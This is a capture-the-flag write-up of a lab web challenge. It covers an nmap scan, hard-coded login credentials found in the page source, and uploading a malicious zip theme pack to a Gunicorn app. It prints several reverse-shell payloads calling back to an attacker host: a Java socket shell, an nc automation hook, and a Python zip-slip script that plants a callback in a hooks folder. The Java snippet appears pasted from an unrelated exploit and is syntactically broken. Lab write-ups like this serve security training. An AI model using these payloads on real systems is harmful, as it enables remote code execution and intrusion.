# The Hallow Shell
![1](1.png)
![2](2.png)

This is a web challange, but there is no port 80 or 443. So let's start with nmap.

## nmap
```sh
$nmap -p- -A -v 10.48.180.69
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-06 10:49 IST

Not shown: 65533 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 1f:2f:50:70:1a:98:ef:12:6b:5e:4a:c6:9d:6f:0e:7b (ECDSA)
|_  256 79:53:e5:1c:e7:5d:dd:41:71:82:44:2a:ab:2e:5c:fc (ED25519)
5000/tcp open  http    Gunicorn
|_http-server-header: gunicorn
| http-title: Byte Lotus \xE2\x80\x94 Room Service
|_Requested resource was /login
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 10:50
Completed NSE at 10:50, 0.00s elapsed
Initiating NSE at 10:50
Completed NSE at 10:50, 0.00s elapsed
Initiating NSE at 10:50
Completed NSE at 10:50, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 37.95 seconds
```

## port 5000
![3](3.png)

So first i check it's source code, and found first creds,
![4](4.png)

```sh
         user: concierge
         pass: StayNoticed2024!
```

and Logged in.
![5](5.png)

So we need to create a `.zip` pack with assets and site.json.
```
Found something on the beach? Upload it as a shell (a .zip souvenir pack) to set the ambiance on the in-room tablets. Each shell must contain a shell.json manifest listing its assets (images, stylesheets).
A shell may include optional automation hooks — the theme worker applies these for you shortly after the shell comes ashore, so you don't have to touch each tablet by hand. Allowed asset types: png jpg gif svg css json.
```

This site check for files inside zip.
So let's create a pack.
First create `shell.json`,
```sh
{
  "title": "Test site",
  "images": [
    "background.jpg",
    "logo.png"
  ],
  "stylesheets": [
    "theme.css"
  ],
  "automation": {
    "onInstall": "shell.json"
  }
}
```

Then add reverse shell into `app.js` file.

```sh
String command = "var host = '192.168.169.31';" +
                       "var port = 9001;" +
                       "var cmd = '/bin/bash';"+
                       "var s = new java.net.Socket(host, port);" +
                       "var p = new java.lang.ProcessBuilder(cmd).redirectErrorStream(true).start();"+
                       "var pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();"+
                       "var po = p.getOutputStream(), so = s.getOutputStream();"+
                       "print ('Connected');"+
                       "while (!s.isClosed()) {"+
                       "    while (pi.available() > 0)"+
                       "        so.write(pi.read());"+
                       "    while (pe.available() > 0)"+
                       "        so.write(pe.read());"+
                       "    while (si.available() > 0)"+
                       "        po.write(si.read());"+
                       "    so.flush();"+
                       "    po.flush();"+
                       "    java.lang.Thread.sleep(50);"+
                       "    try {"+
                       "        p.exitValue();"+
                       "        break;"+
                       "    }"+
                       "    catch (e) {"+
                       "    }"+
                       "}"+
                       "p.destroy();"+
                       "s.close();";
String x = "\"\".getClass().forName(\"javax.script.ScriptEngineManager\").newInstance().getEngineByName(\"JavaScript\").eval(\""+command+"\")";
ref.add(new StringRefAddr("x", x);
```

Then let's create zip and try to upload it.
```sh
$zip -r test.zip .
  adding: shell.json (deflated 46%)
  adding: app.js (deflated 69%)
  adding: logo.png (deflated 4%)
```

Next, after many retry successfully created a shell or page on site.
```
$zip -r test.zip .
  adding: app.js (deflated 69%)
  adding: logo.png (deflated 4%)
  adding: test.html (deflated 29%)
  adding: shell.json (deflated 32%)
```
![6](6.png)

But can't access it. So next, let's make it run command.
```sh
{
  "title": "Test sitev2",
  "name": "mayomacamv2",
  "images": [
    "background.jpg",
    "logo.png"
  ],
  "stylesheets": [
    "theme.css"
  ],
  "automation": [
    {
      "type": "post_install",
      "exec": "nc -c /bin/bash 192.168.169.31 9001"
    }
  ]
}
```
![7](7.png)
It failed. After many failed attempt,
![8](8.png)

decide to check with `zip slip` attack : https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Zip%20Slip

Ater much test, found what i was doing wrong.
![9](9.png)

This also tells me that this `shells folder is in same folder as others, so need to test different things and find proper depth to get our shell running, until we make it work.
While 

```sh
Found something on the beach? Upload it as a shell (a .zip souvenir pack) to set the ambiance on the in-room tablets. Each shell must contain a shell.json manifest listing its assets (images, stylesheets).
A shell may include optional automation hooks — the theme worker applies these for you shortly after the shell comes ashore, so you don't have to touch each tablet by hand. Allowed asset types: png jpg gif svg css json.
```

This tells us all we need to know to run scripts. It tells us to upload a zip file which contain a json file. while file has optional automation hooks, this means files in hook folder, we be run as soon as files are there. So we didnt have to manually run it.

And even after many try i failed do it.
So, use this script to create zip,
```sh
import json
import zipfile

LHOST = "192.168.169.31"
LPORT = 4444

manifest = {
    "name": "shoreline-update",
    "assets": []
}

callback = f'''
import os
import pty
import socket

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(({LHOST!r}, {LPORT}))

for descriptor in (0, 1, 2):
    os.dup2(sock.fileno(), descriptor)

pty.spawn("/bin/bash")
'''

with zipfile.ZipFile("reverse-shell.zip", "w") as archive:
    archive.writestr("shell.json", json.dumps(manifest))
    archive.writestr("../../hooks/callback.py", callback)

print("Created reverse-shell.zip")
```

And we uploaded the zip,
![10](10.png)

and got shell.
![11](11.png)


